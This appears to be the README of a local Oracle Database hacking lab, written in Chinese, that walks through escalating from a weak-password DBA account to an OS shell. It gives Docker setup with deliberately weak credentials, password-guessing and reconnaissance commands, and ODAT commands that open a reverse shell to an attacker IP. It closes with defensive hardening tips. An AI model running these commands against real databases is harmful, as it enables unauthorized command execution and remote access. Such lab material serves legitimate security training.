# oracle-shell-lab

Oracle 数据库「DBA → OS shell」靶场。只用于本地 / 有书面授权的环境。

## 目录

- `docker-compose.yml`：Oracle Free 23ai（`23-full`，带 JVM）
- `init/01_lab_setup.sql`：首次启动自动建低权账号和弱口令 DBA
- `exploit.sql`：三条逃逸路径的可执行 PL/SQL
- `probe.py`：端口连通性探测（stdlib 零依赖）
- `listener.py` + `reverse.sql`：不用 ODAT 的反弹 shell 方案（stdlib 零依赖）
- `练习手册.md`：分关实操、原理拆解与报错判读

## 环境要求

- Docker Desktop（Apple Silicon 可直接跑，23.5+ 镜像有 arm64）
- Kali Linux（攻击机，任何虚拟化方式，和 Mac 同网段）
- 内存建议 4GB+ 给容器

> Oracle XE 没有 ARM 版；本靶场用 Oracle Free 23ai，服务名 `FREEPDB1`。

## 启动

```bash
cd /Users/liyuhang/代码库/靶场/oracle-shell-lab
docker compose up -d
docker compose ps                  # 等 STATUS 变 healthy，首次约 2-5 分钟
docker logs -f oracle-shell-lab    # 看到 DATABASE IS READY TO USE! 后 Ctrl-C
```

停止 / 重置：

```bash
docker compose down       # 停容器，数据保留
docker compose down -v    # 连数据卷一起删；改了 init/*.sql 必须这样才生效
```

## 连接信息

- 监听：`127.0.0.1:1521`
- 服务名：`FREEPDB1`
- SYS / SYSTEM：`Oracle123`
- 低权限起点：`labuser` / `LabPass123`
- 弱口令 DBA：`dba_lab` / `DbaPass123`

容器内直接连（不用装客户端）：

```bash
docker exec -it oracle-shell-lab sqlplus / as sysdba
docker exec -it oracle-shell-lab sqlplus labuser/LabPass123@localhost:1521/FREEPDB1
```

## 关卡

### 第一关：信息收集

```bash
python3 probe.py                            # 127.0.0.1:1521
nmap --script oracle-* -p 1521 <MacIP>
odat sidguesser -s <MacIP> -p 1521
odat passwordguesser -s <MacIP> -d FREEPDB1
```

Kali 装 ODAT：`sudo apt update && sudo apt install odat`。若报 `ImportError: importlib_resources`，补 `python3 -m pip install importlib_resources`。

### 第二关：拿到 DBA

本靶场直接给了弱口令 `dba_lab/DbaPass123`。验证权限：

```bash
docker exec -it oracle-shell-lab sqlplus dba_lab/DbaPass123@localhost:1521/FREEPDB1
SQL> SELECT PRIVILEGE FROM SESSION_PRIVS WHERE PRIVILEGE = 'CREATE EXTERNAL JOB';
```

### 第三关：DBA → OS shell

在容器内跑现成脚本：

```bash
docker exec -it oracle-shell-lab sqlplus / as sysdba @/lab/exploit.sql
```

验证三个落地文件：

```bash
docker exec oracle-shell-lab cat /tmp/pwned_scheduler
docker exec oracle-shell-lab ls -l /tmp/pwned_java
docker exec oracle-shell-lab cat /tmp/pwned_utl.txt
```

从 Kali 打反弹（ODAT 会自动开监听，不用手动 `nc -lvp`）：

```bash
odat dbmsscheduler -s <MacIP> -d FREEPDB1 -U sys -P Oracle123 --reverse-shell <KaliIP> 4444
odat java -s <MacIP> -d FREEPDB1 -U sys -P Oracle123 --sysdba --shell
```

## 认知纠错

- 旧结论：`sqlmap --os-shell` 能直接打 Oracle 出 shell。
- 新证据：sqlmap 官网特性列表注明 OS command execution / 文件读写只支持 MySQL、PostgreSQL、MSSQL；Oracle 上应改用 ODAT 或手工 PL/SQL。

## 常见坑

- 当前 Kali（kali-rolling arm64）源里没有 `odat` 包，`apt install odat` 会报 `无法定位软件包 odat`；GitHub standalone 只有 x86_64。反弹改用仓库自带的 `listener.py` + `reverse.sql`，零依赖。
- 镜像从 GHCR 拉：`ghcr.io/gvenzl/oracle-free:23-full`。本机代理下 Docker Hub 的 `registry-1.docker.io` 返回 502，GHCR 正常。
- compose 里设了 `network_mode: bridge`：本机已有 40+ 个 bridge 网络，Docker 默认地址池被占满，新建网络会报 `all predefined address pools have been fully subnetted`。
- `slim` 镜像可能缺 OJVM，Java 方法要 `23-full`。
- 改了 `init/*.sql` 不生效：必须 `docker compose down -v` 重建数据卷。
- 从 Kali 连 `127.0.0.1` 指的是 Kali 自己；要填 Mac 的局域网 IP。
- ODAT 的 `dbmsscheduler` 模块不支持在参数里带 `>` 等重定向符；写文件用 `utlfile` 模块或手工 `exploit.sql`。
- Oracle XE 在 Apple Silicon 上只能靠 colima x86_64 模拟；本靶场已绕开这个问题。

## 防御视角

- 应用账号绝不授予 DBA。
- 撤销普通用户的 `CREATE EXTERNAL JOB`、`CREATE ANY DIRECTORY`、JAVA 权限。
- 限制 `UTL_HTTP` / `UTL_TCP` 出网。
- 审计 `DBMS_SCHEDULER.CREATE_JOB`、`CREATE JAVA SOURCE`、`CREATE DIRECTORY`。

## 边界

仅在本地靶场或持有书面授权的环境使用。不要对未授权目标执行上述命令。
